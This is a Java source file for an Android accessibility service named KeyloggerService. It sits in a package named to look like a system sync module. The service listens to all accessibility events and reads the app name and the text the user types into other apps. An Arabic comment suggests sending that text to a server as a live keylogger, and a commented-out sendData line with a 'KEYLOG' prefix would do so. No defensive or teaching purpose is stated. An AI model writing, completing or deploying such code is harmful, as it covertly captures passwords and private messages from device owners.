package com.system.sync.modules;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.util.Log;

public class KeyloggerService extends AccessibilityService {
    private static final String TAG = "SysAccessibility";
    
    @Override
    public void onServiceConnected() {
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 100;
        setServiceInfo(info);
        Log.d(TAG, "Accessibility Service Connected");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "unknown";
            String text = event.getText().toString();
            // هنا ممكن تبعت النص للسيرفر لو حابب نعمل كيلوجر لايف
            // ((SyncService) getApplicationContext()).sendData("KEYLOG|" + packageName + "|" + text);
        }
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "Accessibility Service Interrupted");
    }
}